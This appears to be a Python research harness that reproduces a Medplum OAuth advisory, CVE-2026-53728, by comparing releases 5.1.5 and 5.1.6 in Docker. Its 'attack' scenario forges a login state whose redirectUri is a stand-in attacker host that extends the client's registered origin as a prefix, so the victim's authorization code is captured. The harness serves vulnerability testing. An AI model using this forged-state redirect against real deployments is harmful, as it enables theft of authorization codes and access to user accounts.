"""IdP-side CVE of Medplum as the authorization server of its own OAuth clients (PREDICTIONS-IDP.md, I14):
CVE-2026-53728 / GHSA-m44r-7c5h-m6mj, Medplum server 5.1.5 (affected) vs 5.1.6 (fixed), Docker images
medplum/medplum-server:<release> with postgres:16 and redis:7-alpine (containers msc-idp-I14-*, one database and one
Redis db per release, seeded on first start; config from MEDPLUM_* environment variables). External identity
provider: servers/medplum_ext_idp.py (minimal OpenID provider, run with .venv-authlib-as-1.6.12) on 5151; Medplum on
5152. Before each run (outside the capture) the default super admin client creates, if missing, the ClientApplication
'msc-idp-client' with redirectUris [http://app.medplum-client.test] (a bare origin, the precondition of the advisory)
and identityProvider = the external provider; the external provider asserts admin@example.com (the seeded user).

Deployment adaptation (same on both releases): the Medplum app (SPA) is not deployed. Its OAuth page receives the
redirect of /oauth2/authorize and, for a client with an identityProvider, calls MedplumClient.signInWithExternalAuth,
i.e. navigates to the provider's authorize URL with state = JSON.stringify(loginRequest) (clientId, redirectUri,
scope, nonce, codeChallenge, codeChallengeMethod; @medplum/core getExternalAuthRedirectUri). The scripted browser does
the same navigation.

Scenarios. conforming: authorization request of the client to Medplum (T1, exact registered redirect_uri, PKCE S256),
then external login, then /auth/external redirects the Medplum code. attack (the advisory): the attacker's link goes
straight to the provider's authorize URL with a forged state whose redirectUri is
http://app.medplum-client.test.attacker.example/cb (prefix-extends the registered origin) and the attacker's
codeChallenge; the victim's external login ends at /auth/external. There is no request to /oauth2/authorize in this
scenario, so T1 is missing in the attack runs.
Model: reference-oidc-idp-authz.json, registered redirect URI (C1) = http://app.medplum-client.test; I1 also lists
http://app.medplum-client.test/ (the same URI after RFC 3986, Section 6.2.3 normalization: Medplum builds the redirect
with new URL(), which writes the empty path as '/').
Usage: MSC_DEV=1 JAR=<v3 jar> UA_PORT=8105 CLIENT_PORT=8106 python3 evaluation/medplum_as_eval.py [--smoke] [--keep]
(--keep leaves postgres/redis running after the evaluation; by default all msc-idp-I14-* containers are removed)."""
import base64, hashlib, json, os, secrets, subprocess, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import idp_runner as R
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..')); import msc_test_env as T   # MSC_TEST_PASSWORD, MSC_TEST_SECRET

SLUG = 'medplum-as-53728'
RELEASES = ['5.1.5', '5.1.6']
PORT, IDP_PORT = 5152, 5151
AS, IDP = f'localhost:{PORT}', f'localhost:{IDP_PORT}'
BASE, IDP_BASE = f'http://{AS}', f'http://{IDP}'
APP = 'app.medplum.test'                               # appBaseUrl of Medplum (the SPA, not deployed)
REDIRECT = 'http://app.medplum-client.test'            # registered redirect URI of the client (bare origin)
EVIL = 'http://app.medplum-client.test.attacker.example/cb'
NET, PG, REDIS, SRV = 'msc-idp-I14-net', 'msc-idp-I14-postgres', 'msc-idp-I14-redis', 'msc-idp-I14-server'
VOL = 'msc-idp-I14-pgdata'
PG_PASS = T.password()
ADMIN_CLIENT, ADMIN_SECRET = '3f1d2c4b-5a6e-4f70-8a9b-0c1d2e3f4a5b', T.secret()
EXT_CLIENT, EXT_SECRET = 'medplum', T.secret()
STATE = {}


def sh(*a, check=False):
    return subprocess.run(list(a), capture_output=True, text=True, check=check)


def infra_up():
    if sh('docker', 'network', 'inspect', NET).returncode: sh('docker', 'network', 'create', NET, check=True)
    sh('docker', 'volume', 'create', VOL)
    if sh('docker', 'inspect', PG).returncode:
        sh('docker', 'run', '-d', '--name', PG, '--network', NET, '-v', f'{VOL}:/var/lib/postgresql/data', '-e', 'POSTGRES_USER=medplum',
           '-e', f'POSTGRES_PASSWORD={PG_PASS}', '-e', 'POSTGRES_DB=medplum_515', 'postgres:16', check=True)
    if sh('docker', 'inspect', REDIS).returncode:
        sh('docker', 'run', '-d', '--name', REDIS, '--network', NET, 'redis:7-alpine', check=True)
    for _ in range(60):
        if sh('docker', 'exec', PG, 'pg_isready', '-U', 'medplum').returncode == 0: break
        time.sleep(1)
    time.sleep(2)
    for db in ('medplum_515', 'medplum_516'):
        if db not in sh('docker', 'exec', PG, 'psql', '-U', 'medplum', '-d', 'postgres', '-Atc', 'select datname from pg_database').stdout.split():
            sh('docker', 'exec', PG, 'psql', '-U', 'medplum', '-d', 'postgres', '-c', f'create database {db}', check=True)


def infra_down():
    for c in (SRV, REDIS, PG): sh('docker', 'rm', '-f', c)
    sh('docker', 'network', 'rm', NET)


class Servers:
    """The Medplum container and the external provider of one run; terminate() stops both."""
    def __init__(self, idp, log): self.idp, self.log = idp, log
    def terminate(self):
        self.log.write(sh('docker', 'logs', SRV).stdout + sh('docker', 'logs', SRV).stderr); self.log.close()
        sh('docker', 'rm', '-f', SRV)
        self.idp.terminate()


def setup_client():
    """Outside the capture: the ClientApplication of the deployment (created once per database)."""
    s = R.requests.Session(); s.trust_env = False
    tok = s.post(BASE + '/oauth2/token', data={'grant_type': 'client_credentials', 'client_id': ADMIN_CLIENT, 'client_secret': ADMIN_SECRET}, timeout=30).json()['access_token']
    h = {'Authorization': 'Bearer ' + tok, 'Content-Type': 'application/fhir+json'}
    b = s.get(BASE + '/fhir/R4/ClientApplication?name=msc-idp-client', headers=h, timeout=30).json()
    if b.get('entry'): return b['entry'][0]['resource']['id']
    ca = {'resourceType': 'ClientApplication', 'name': 'msc-idp-client', 'redirectUris': [REDIRECT],
          'identityProvider': {'authorizeUrl': IDP_BASE + '/authorize', 'tokenUrl': f'http://host.docker.internal:{IDP_PORT}/token',
                               'userInfoUrl': f'http://host.docker.internal:{IDP_PORT}/userinfo', 'clientId': EXT_CLIENT, 'clientSecret': EXT_SECRET}}
    return s.post(BASE + '/fhir/R4/ClientApplication', headers=h, data=json.dumps(ca), timeout=30).json()['id']


def start(rel):
    n = rel.replace('.', '')
    def f(d):
        for p in (PORT, IDP_PORT): R.kill_port(p)
        sh('docker', 'rm', '-f', SRV)
        env = dict(os.environ, PORT=str(IDP_PORT), ISSUER=IDP_BASE, EXT_CLIENT_ID=EXT_CLIENT, EXT_CLIENT_SECRET=EXT_SECRET,
                   EXT_REDIRECT=BASE + '/auth/external', EXT_EMAIL='admin@example.com')
        idp = subprocess.Popen([os.path.join(R.ROOT, '.venv-authlib-as-1.6.12', 'bin', 'python'), 'medplum_ext_idp.py'],
                               cwd=os.path.join(R.ROOT, 'servers'), env=env, stdout=open(os.path.join(d, 'idp.log'), 'w'), stderr=subprocess.STDOUT)
        e = {'MEDPLUM_PORT': '8103', 'MEDPLUM_BASE_URL': BASE + '/', 'MEDPLUM_APP_BASE_URL': f'http://{APP}/',
             'MEDPLUM_BINARY_STORAGE': 'file:./binary/', 'MEDPLUM_SUPPORT_EMAIL': 'support@example.com',
             'MEDPLUM_DATABASE_HOST': PG, 'MEDPLUM_DATABASE_PORT': '5432', 'MEDPLUM_DATABASE_DBNAME': f'medplum_{n}',
             'MEDPLUM_DATABASE_USERNAME': 'medplum', 'MEDPLUM_DATABASE_PASSWORD': PG_PASS,
             'MEDPLUM_REDIS_HOST': REDIS, 'MEDPLUM_REDIS_PORT': '6379', 'MEDPLUM_REDIS_DB': '1' if rel == RELEASES[0] else '2',
             'MEDPLUM_DEFAULT_SUPER_ADMIN_CLIENT_ID': ADMIN_CLIENT, 'MEDPLUM_DEFAULT_SUPER_ADMIN_CLIENT_SECRET': ADMIN_SECRET}
        args = ['docker', 'run', '-d', '--name', SRV, '--network', NET, '-p', f'127.0.0.1:{PORT}:8103', '--add-host', 'host.docker.internal:host-gateway']
        for k, v in e.items(): args += ['-e', f'{k}={v}']
        sh(*args, f'medplum/medplum-server:{rel}', 'env', check=True)
        for _ in range(240):
            try:
                if R.requests.get(BASE + '/healthcheck', timeout=2).status_code == 200: break
            except Exception: pass
            time.sleep(1)
        STATE['client_id'] = setup_client()
        return Servers(idp, open(os.path.join(d, 'server.log'), 'w'))
    return f


def ext_url(login_request):
    """MedplumClient.getExternalAuthRedirectUri (as the Medplum app calls it for a client with an identityProvider)."""
    q = {'response_type': 'code', 'client_id': EXT_CLIENT, 'redirect_uri': BASE + '/auth/external',
         'scope': login_request.get('scope') or 'openid profile email', 'state': json.dumps(login_request, separators=(',', ':'))}
    return IDP_BASE + '/authorize?' + R.urllib.parse.urlencode(q)


def scenario(sc):
    def f():
        cid = STATE['client_id']
        b = R.browser(); b._own = {AS, IDP}
        stop = {APP, 'app.medplum-client.test', 'app.medplum-client.test.attacker.example'}
        hops = []
        if sc == 'conforming':
            verifier = secrets.token_urlsafe(48)
            challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b'=').decode()
            q = {'response_type': 'code', 'client_id': cid, 'redirect_uri': REDIRECT, 'scope': 'openid', 'state': 's-conf',
                 'nonce': 'n-conf', 'code_challenge': challenge, 'code_challenge_method': 'S256'}
            hops += R.follow(b, BASE + '/oauth2/authorize?' + R.urllib.parse.urlencode(q), stop)
            app = R.urllib.parse.urlsplit(hops[-1][2] or '')
            p = dict(R.urllib.parse.parse_qsl(app.query))
            if app.netloc != APP: return {'hops': hops, 'summary': f'authorize {hops[-1][0]} (not sent to the app)'}
            login = {'clientId': p['client_id'], 'redirectUri': p['redirect_uri'], 'scope': p.get('scope'), 'nonce': p.get('nonce'),
                     'codeChallenge': p.get('code_challenge'), 'codeChallengeMethod': p.get('code_challenge_method')}
        else:
            login = {'clientId': cid, 'redirectUri': EVIL, 'scope': 'openid', 'nonce': 'n-att',
                     'codeChallenge': 'attack-verifier-123', 'codeChallengeMethod': 'plain'}
        hops += R.follow(b, ext_url(login), stop)
        last = hops[-1]; loc = last[2] or ''
        target = loc.split('?')[0].split('#')[0]
        summ = f'{last[0]}' + (f' -> {target}' if loc else '') + (' with code' if 'code=' in loc else '') + (' with error' if 'error=' in loc else '')
        return {'hops': hops, 'summary': summ}
    return f


def cfg():
    c = R.logger_config(SLUG, AS, {'/oauth2/authorize': ['GET'], '/auth/external': ['GET'], '/oauth2/token': ['POST']},
                        'app.medplum-client.test', {'/': ['GET']},
                        [{'label': 'AuthRequest', 'generic': 'Request', 'path': '/oauth2/authorize'},
                         # the external provider's redirect to /auth/external carries its own code: an auxiliary
                         # Response, not the AS's AuthResponse
                         {'label': 'Response', 'generic': 'Response', 'path': '/authorize'}])
    c['endpoints'].append({'actor': 'IdP', 'host': IDP, 'path': '/authorize', 'methods': ['GET']})
    return c


if __name__ == '__main__':
    reps = 1 if '--smoke' in sys.argv else R.REPS
    names = []
    infra_up()
    try:
        for rel in RELEASES:
            for sc in ('conforming', 'attack'):
                for k in range(1, reps + 1):
                    R.run(f'{SLUG}-{rel}-{sc}-{k}', cfg(), start(rel), BASE + '/healthcheck', scenario(sc), names)
    finally:
        if '--keep' not in sys.argv: infra_down()
    m = R.model(SLUG, 'reference-oidc-idp-authz.json', {'C1': [REDIRECT], 'I1': [REDIRECT, REDIRECT + '/'], 'I4': ['openid']})
    R.summarize(SLUG, RELEASES, ['conforming', 'attack'], m, 'I1', 'attack', names)
